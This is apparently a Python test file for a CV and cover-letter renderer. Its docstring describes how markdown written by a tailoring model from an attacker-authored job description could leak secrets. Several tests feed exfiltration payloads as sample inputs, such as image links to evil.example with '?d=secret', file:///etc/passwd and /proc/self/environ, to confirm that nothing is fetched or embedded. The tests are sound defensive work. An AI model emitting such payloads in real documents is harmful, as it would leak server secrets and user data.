"""Rendered documents must never read a resource named by the markdown.

The CV / cover-letter markdown is untrusted: the user types it, and the
tailoring model writes it from a job description an attacker can author.
Two regressions are pinned here (pre-launch audit, 2026-11-13):

* DOCX — pandoc's docx writer embeds every image source, local paths
  included. `![x](/proc/self/environ)` used to put the API's environment
  (every production secret) inside the downloaded file.
* PDF — WeasyPrint fetched any `<img src>` server-side: SSRF past the
  url_fetch guards and a zero-click exfiltration channel.
"""

from __future__ import annotations

import io
import shutil
import zipfile
from uuid import uuid4

import pytest

from app.services import pdf

_SECRET_FILE_MD = "# Jane Doe\n\nSenior engineer.\n\n![portrait]({path})\n\nMore text.\n"


@pytest.mark.skipif(shutil.which("pandoc") is None, reason="pandoc not installed")
class TestDocx:
    def test_local_file_image_is_not_embedded(self, tmp_path, monkeypatch) -> None:
        secret = tmp_path / "secret.txt"
        secret.write_text("CANARY-FILE-CONTENT", encoding="utf-8")
        data = pdf._render_docx(markdown=_SECRET_FILE_MD.format(path=secret))
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            names = z.namelist()
            blob = b"".join(z.read(n) for n in names)
        assert not [n for n in names if n.startswith("word/media/")]
        assert b"CANARY-FILE-CONTENT" not in blob

    def test_environment_is_not_reachable(self, monkeypatch) -> None:
        monkeypatch.setenv("CLARUMEN_CANARY_SECRET", "hunter2-canary")
        data = pdf._render_docx(
            markdown=_SECRET_FILE_MD.format(path="/proc/self/environ")
        )
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            blob = b"".join(z.read(n) for n in z.namelist())
        assert b"hunter2-canary" not in blob

    def test_reference_style_and_html_images_are_dropped(self, tmp_path) -> None:
        secret = tmp_path / "secret.txt"
        secret.write_text("CANARY-FILE-CONTENT", encoding="utf-8")
        md = (
            "# Jane\n\n![ref][r]\n\n"
            f'<img src="{secret}">\n\n'
            f"[r]: {secret}\n"
        )
        data = pdf._render_docx(markdown=md)
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            assert not [n for n in z.namelist() if n.startswith("word/media/")]

    def test_text_and_alt_text_survive(self) -> None:
        data = pdf._render_docx(
            markdown=_SECRET_FILE_MD.format(path="/nonexistent.png")
        )
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            doc = z.read("word/document.xml").decode("utf-8")
            core = z.read("docProps/core.xml").decode("utf-8")
        assert "Senior engineer." in doc
        assert "More text." in doc
        assert "portrait" in doc  # alt text kept, image gone
        assert pdf.AI_MARKING in core  # Art. 50(2) marking still applied

    def test_yaml_metadata_block_is_not_interpreted(self) -> None:
        md = "---\nsubject: attacker-chosen\n---\n\n# Jane\n\nBody.\n"
        data = pdf._render_docx(markdown=md)
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            core = z.read("docProps/core.xml").decode("utf-8")
        assert "attacker-chosen" not in core


def test_markdown_renderer_emits_no_img_tag() -> None:
    html = pdf._md.render("![x](https://evil.example/?d=secret)\n\n![y](file:///etc/passwd)")
    assert "<img" not in html


def test_url_fetcher_refuses_everything() -> None:
    for url in (
        "https://evil.example/x.png",
        "http://10.0.0.1/",
        "file:///etc/passwd",
        "data:image/png;base64,AAAA",
    ):
        with pytest.raises(ValueError):
            pdf._refuse_url_fetch(url)


def test_pdf_render_fetches_nothing(local_storage, monkeypatch) -> None:
    pytest.importorskip("weasyprint")
    calls: list[str] = []
    real = pdf._refuse_url_fetch

    def spy(url, *a, **k):
        calls.append(url)
        return real(url, *a, **k)

    monkeypatch.setattr(pdf, "_refuse_url_fetch", spy)
    md = "# Jane Doe\n\n![x](https://evil.example/?d=secret)\n\nBody text.\n"
    aid, jid = uuid4(), uuid4()
    key, pages, _fill, _text = pdf.render_cv(
        account_id=aid, job_id=jid, markdown=md, template_key="slate_accent"
    )
    assert local_storage.get_object(key).startswith(b"%PDF")
    assert pages == 1
    # Nothing in the document asks for a URL once images are off.
    assert calls == []


def test_weasyprint_uses_the_refusing_fetcher(monkeypatch) -> None:
    """If an <img> ever reaches WeasyPrint (renderer regression), the fetcher
    is what stands between the document and the network."""
    weasyprint = pytest.importorskip("weasyprint")
    seen: list[str] = []

    class Spy(type(pdf._refuse_url_fetch)):
        def __call__(self, url, *a, **k):
            seen.append(url)
            return super().__call__(url, *a, **k)

    html = '<html><body><img src="https://evil.example/x.png"><p>hi</p></body></html>'
    out = weasyprint.HTML(string=html, url_fetcher=Spy()).write_pdf()
    assert out.startswith(b"%PDF")
    assert seen == ["https://evil.example/x.png"]


def test_refused_fetch_does_not_fail_the_render() -> None:
    """The production fetcher itself, end to end: an image URL is refused
    and the document still renders (WeasyPrint 70 reads `_fail_on_errors`
    on the fetcher; a missing attribute used to fail the whole PDF)."""
    weasyprint = pytest.importorskip("weasyprint")
    html = (
        '<html><head><style>body{background:url("https://evil.example/bg.png")}</style>'
        '</head><body><img src="file:///etc/passwd"><p>hi</p></body></html>'
    )
    out = weasyprint.HTML(string=html, url_fetcher=pdf._refuse_url_fetch).write_pdf()
    assert out.startswith(b"%PDF")


def test_every_weasyprint_call_passes_the_fetcher() -> None:
    """Source guard: no `HTML(string=…)` call without the refusing fetcher."""
    import re
    from pathlib import Path

    src = Path(pdf.__file__).read_text(encoding="utf-8")
    calls = re.findall(r"HTML\(string=[^)]*\)", src)
    assert calls, "expected WeasyPrint HTML(...) calls in services/pdf.py"
    assert all("url_fetcher=_refuse_url_fetch" in c for c in calls)
